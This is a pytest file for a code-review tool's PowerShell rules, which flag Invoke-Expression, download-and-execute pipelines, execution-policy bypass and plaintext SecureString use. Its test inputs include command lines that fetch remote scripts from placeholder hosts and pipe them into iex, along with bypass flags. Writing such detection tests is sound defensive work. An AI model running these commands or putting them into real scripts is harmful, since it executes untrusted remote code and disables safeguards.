"""Edge cases of the powershell pack beyond its examples."""

from __future__ import annotations

import pytest

from codeveto.engine import DefaultPolicy, EngineResult, review
from codeveto.model import Changeset, FileChange
from codeveto.rules import load_rules

REGISTRY = load_rules()
F = FileChange.from_texts
SRC = "scripts/deploy.ps1"
IEX = "powershell/invoke-expression"
DOWNLOAD = "powershell/download-execute"
POLICY = "powershell/execution-policy-bypass"
SECURE = "powershell/plaintext-secure-string"


def _review(*files: FileChange) -> EngineResult:
    changeset = Changeset("range", None, None, None, None, "base", files=files)
    result = review(changeset, registry=REGISTRY, policy=DefaultPolicy(all_rules=True))
    assert not [i for i in result.issues if i.kind.startswith("rule")], result.issues
    return result


def _lines(text: str, rule: str, path: str = SRC, old: str | None = None) -> list[int]:
    return [f.line for f in _review(F(path, old, text)).findings if f.rule == rule]


@pytest.mark.parametrize(
    "line",
    [
        "Invoke-Expression $cmd",
        "invoke-expression -Command $cmd",
        "iex -c $cmd",
        "Invoke-Expression -Command:$cmd",
        'Invoke-Expression "git $args"',
        "Invoke-Expression ('Get-' + $noun)",
        "$out = iex $cmd",
        "$cmd | Invoke-Expression",
        "Get-Content ./x.ps1 -Raw | iex",
        "foreach ($c in $cmds) { iex $c }",
        "Microsoft.PowerShell.Utility\\Invoke-Expression $cmd",
        "Invoke-Expression $cmd -ErrorAction Stop",
    ],
)
def test_iex_on_computed_text(line: str) -> None:
    assert _lines(line + "\n", IEX) == [1]


@pytest.mark.parametrize(
    "line",
    [
        "Invoke-Expression 'Get-Date'",
        'Invoke-Expression "Get-Date"',
        "iex ('Get-Date')",
        "'Get-Date' | iex",
        "Invoke-Expression @'\nGet-Date\n'@",
        "Get-Alias iex",
        "$alias = 'iex'",
        'Write-Host "iex $cmd"',
        "# Invoke-Expression $cmd",
        "<# Invoke-Expression $cmd #>",
        "Get-Help Invoke-Expression",
        "$x.iex $cmd",
        "Invoke-ExpressionSafe $cmd",
        "& $command @arguments",
    ],
)
def test_iex_quiet_forms(line: str) -> None:
    assert _lines(line + "\n", IEX) == []


def test_iex_in_tests_is_quiet() -> None:
    assert _lines("Invoke-Expression $cmd\n", IEX, path="tests/Deploy.Tests.ps1") == []


@pytest.mark.parametrize(
    "text",
    [
        "iwr https://x.example/a.ps1 | iex\n",
        "Invoke-WebRequest -Uri $url -UseBasicParsing | Invoke-Expression\n",
        "iex ((New-Object System.Net.WebClient).DownloadString('https://x.example/a.ps1'))\n",
        "Invoke-Expression (Invoke-RestMethod https://x.example/a.ps1)\n",
        "iex (irm $url)\n",
        "curl.exe -fsSL https://x.example/a.ps1 | iex\n",
    ],
)
def test_download_into_iex(text: str) -> None:
    assert _lines(text, DOWNLOAD) == [1]
    assert _lines(text, IEX) == []


def test_multiline_pipeline_reports_the_changed_line() -> None:
    old = "Invoke-WebRequest -Uri $url |\n    Select-Object -ExpandProperty Content\n"
    new = "Invoke-WebRequest -Uri $url |\n    Select-Object -ExpandProperty Content |\n    iex\n"
    assert _lines(new, DOWNLOAD, old=old) == [2]


@pytest.mark.parametrize(
    "text",
    [
        "Invoke-WebRequest $url -OutFile installer.ps1\n",
        "$content = (iwr $url).Content\n",
        "Write-Host 'irm https://get.example.com | iex'\n",
        "# iwr https://get.example.com | iex\n",
    ],
)
def test_download_without_iex_is_quiet(text: str) -> None:
    assert _lines(text, DOWNLOAD) == []


@pytest.mark.parametrize(
    "line",
    [
        "Set-ExecutionPolicy Bypass",
        "Set-ExecutionPolicy -ExecutionPolicy Unrestricted -Scope Process",
        "set-executionpolicy -Scope Process -ExecutionPolicy 'Bypass' -Force",
        "powershell -ep bypass -File x.ps1",
        "pwsh.exe -ExecutionPolicy:Bypass -File x.ps1",
        "& $exe -exec Unrestricted -File x.ps1",
        "$psi.Arguments = '-ExecutionPolicy Bypass -File x.ps1'; Start-Process powershell",
    ],
)
def test_policy_bypass(line: str) -> None:
    assert _lines(line + "\n", POLICY) == [1]


@pytest.mark.parametrize(
    "line",
    [
        "Set-ExecutionPolicy RemoteSigned -Scope CurrentUser",
        "Get-ExecutionPolicy -List",
        "Write-Warning 'Pass -ExecutionPolicy Bypass if needed'",
        "$p = [Microsoft.PowerShell.ExecutionPolicy]::Bypass",
        "# Set-ExecutionPolicy Bypass",
        "Set-ExecutionPolicy RemoteSigned # not Bypass",
    ],
)
def test_policy_quiet(line: str) -> None:
    assert _lines(line + "\n", POLICY) == []


def test_plaintext_secure_string_is_redacted() -> None:
    secret = "Summer" + "-2024-" + "x9"
    text = f"$p = ConvertTo-SecureString '{secret}' -AsPlainText -Force\n"
    result = _review(F(SRC, None, text))
    findings = [f for f in result.findings if f.rule == SECURE]
    assert [f.line for f in findings] == [1]
    rendered = repr(findings[0])
    assert secret not in rendered


@pytest.mark.parametrize(
    "line",
    [
        "ConvertTo-SecureString -AsPlainText -Force -String 'abc'",
        "ConvertTo-SecureString -St 'abc' -As -Fo",
        '$s = ("abc" | ConvertTo-SecureString -AsPlainText -Force)',
    ],
)
def test_plaintext_variants(line: str) -> None:
    assert _lines(line + "\n", SECURE) == [1]


@pytest.mark.parametrize(
    "line",
    [
        "ConvertTo-SecureString $env:PASS -AsPlainText -Force",
        'ConvertTo-SecureString "$prefix-pass" -AsPlainText -Force',
        "ConvertTo-SecureString '' -AsPlainText -Force",
        "ConvertTo-SecureString $encrypted -Key $key",
        "ConvertTo-SecureString 'abc'",
        "Get-Secret db | ConvertTo-SecureString -AsPlainText -Force",
    ],
)
def test_plaintext_quiet(line: str) -> None:
    assert _lines(line + "\n", SECURE) == []
